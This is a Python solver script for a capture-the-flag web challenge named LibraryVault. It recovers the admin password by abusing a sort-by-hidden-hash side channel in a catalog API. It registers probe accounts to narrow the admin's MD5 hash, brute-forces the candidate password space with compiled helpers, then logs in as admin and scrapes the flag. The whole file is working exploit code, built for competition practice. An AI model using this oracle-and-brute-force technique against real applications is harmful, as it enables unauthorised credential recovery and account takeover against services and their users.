#!/usr/bin/env python3
"""LibraryVault solver: exploit the ORDER BY passwordhash side channel.

The catalog API hides the passwordhash column but lets us sort users by it.
By registering users with known passwords we get comparisons between the
admin's unknown MD5 hash and known MD5 hashes.  We narrow the admin hash to an
interval containing a handful of candidates from the EMP-######### space,
brute-force that space once for hashes inside the interval, register those
candidate passwords as users, and read the tie position of admin to find the
exact password.  No flag is submitted anywhere.
"""
import hashlib, json, os, re, secrets, subprocess, sys, time
import requests, urllib3
urllib3.disable_warnings()

HERE = os.path.dirname(os.path.abspath(__file__))
BASE = os.environ.get("LV_BASE") or (sys.argv[1] if len(sys.argv) > 1 else "https://1lkaqxuuwmitbnf20mho5f-web-libraryvault.instances.bsides.shellmates.club")
for _tool, _src in (("probe_find", "probe_find.c"), ("scan_target", "scan_target.c")):
    if not os.path.exists(os.path.join(HERE, _tool)):
        import subprocess as _sp
        _sp.check_call(["gcc", "-O3", "-march=native", "-pthread", os.path.join(HERE, _src), "-o", os.path.join(HERE, _tool)])
C_TARGET = float(os.environ.get("LV_C", "24"))
N = 10**9
FULL = 1 << 128

s = requests.Session(); s.verify = False
rand = secrets.token_hex(3)
STATE = os.path.join(HERE, "libvault_state.json")

def request_retry(method, path, **kw):
    last = None
    for attempt in range(8):
        try:
            r = s.request(method, BASE + path, timeout=15, **kw)
            return r
        except Exception as exc:
            last = exc
            time.sleep(0.5 * (attempt + 1))
    raise last

def reg(username, password):
    r = request_retry("POST", "/api/register", json={"username": username, "password": password})
    if r.status_code == 409:
        return False
    if r.status_code != 200:
        raise RuntimeError(f"register {username}: {r.status_code} {r.text}")
    return True

def sorted_users():
    r = request_retry("GET", "/api/catalog", params={"table": "users", "sort": "passwordhash"})
    r.raise_for_status()
    return r.json()

def pos(users, name):
    for i, row in enumerate(users):
        if row["username"] == name:
            return i
    return None

probe_idx = 0
if os.environ.get("LV_LO") and os.environ.get("LV_HI"):
    lo = int(os.environ["LV_LO"], 16); hi = int(os.environ["LV_HI"], 16)
elif os.path.exists(STATE):
    st = json.load(open(STATE)); lo = int(st["lo"], 16); hi = int(st["hi"], 16)
else:
    lo = 0; hi = FULL - 1
expected = N * (hi - lo) / FULL
print(f"[*] start interval [{lo:032x}, {hi:032x}] expected {expected:.2f}")

print(f"[*] initial candidates expected: {expected:.1f}")

while expected > C_TARGET:
    probe_idx += 1
    lo_h = f"{lo:032x}"; hi_h = f"{hi:032x}"
    t0 = time.time()
    out = subprocess.check_output([os.path.join(HERE, "probe_find"), lo_h, hi_h]).decode().strip()
    probe_pw, probe_hash = out.split()
    verify = hashlib.md5(probe_pw.encode()).hexdigest()
    assert verify == probe_hash, (verify, probe_hash)
    assert lo < int(probe_hash, 16) < hi, "probe outside interval"
    print(f"[*] round {probe_idx}: probe {probe_pw} -> {probe_hash} (search {time.time()-t0:.1f}s)")
    uname = f"pr{rand}{probe_idx}"
    reg(uname, probe_pw)
    users = sorted_users()
    pa, pp = pos(users, "admin"), pos(users, uname)
    assert pa is not None and pp is not None
    if pa < pp:
        # admin (id 1) sorts before probe -> T <= probe_hash; password spaces
        # are disjoint so T < probe_hash.
        hi = int(probe_hash, 16)
        side = "<"
    else:
        lo = int(probe_hash, 16)
        side = ">"
    expected = N * (hi - lo) / FULL
    json.dump({"lo": f"{lo:032x}", "hi": f"{hi:032x}"}, open(STATE, "w"))
    print(f"    admin {side} probe; interval [{lo:032x}, {hi:032x}] expected candidates ~{expected:.2f}")

lo_h = f"{lo:032x}"; hi_h = f"{hi:032x}"
print(f"[*] brute-forcing all {N} EMP-######## passwords in ({lo_h}, {hi_h}) ...")
t0 = time.time()
scan = subprocess.run([os.path.join(HERE, "scan_target"), lo_h, hi_h],
                      capture_output=True, text=True)
print(scan.stderr.strip())
cands = []
for line in scan.stdout.strip().splitlines():
    pw, h = line.split()
    assert hashlib.md5(pw.encode()).hexdigest() == h
    assert lo < int(h, 16) < hi
    cands.append((h, pw))
cands.sort()
print(f"[*] scan {time.time()-t0:.1f}s; {len(cands)} candidate(s):")
for h, pw in cands:
    print("   ", pw, h)

# Register each candidate password; its rowid is greater than admin's id=1, so
# SQLite's rowid-ordered tie break puts admin first among equal hashes.  The
# number of candidate rows before admin is the index of the real hash.
unames = []
for i, (h, pw) in enumerate(cands):
    uname = f"cd{rand}{i}"
    reg(uname, pw)
    unames.append(uname)
users = sorted_users()
filtered = [row["username"] for row in users if row["username"] in ("admin",) or row["username"] in set(unames)]
admin_idx = filtered.index("admin")
print(f"[*] filtered order: {filtered[:10]} ... admin at index {admin_idx}")
order_idx = admin_idx  # candidates before admin = hashes strictly below T
assert 0 <= order_idx < len(cands), (order_idx, len(cands))
answer = cands[order_idx][1]
print(f"[+] admin password = {answer}")

# Login and fetch /admin
for attempt in range(8):
    r = request_retry("POST", "/login", data={"username": "admin", "password": answer}, allow_redirects=False)
    if r.status_code == 429:
        print("[*] login rate-limited, waiting 6s")
        time.sleep(6)
        continue
    if r.status_code == 302:
        print("[+] logged in as admin ->", r.headers.get("location"))
        break
    print("[!] login failed status", r.status_code)
    time.sleep(6)
else:
    raise SystemExit("could not log in")

r = request_retry("GET", "/admin")
print("[*] /admin", r.status_code, len(r.text))
m = re.search(r"shellmates\{[^}]+\}", r.text)
print("[+] FLAG:", m.group(0) if m else "NOT FOUND")
if m:
    open(os.path.join(HERE, "libvault_flag.txt"), "w").write(m.group(0) + "\n")
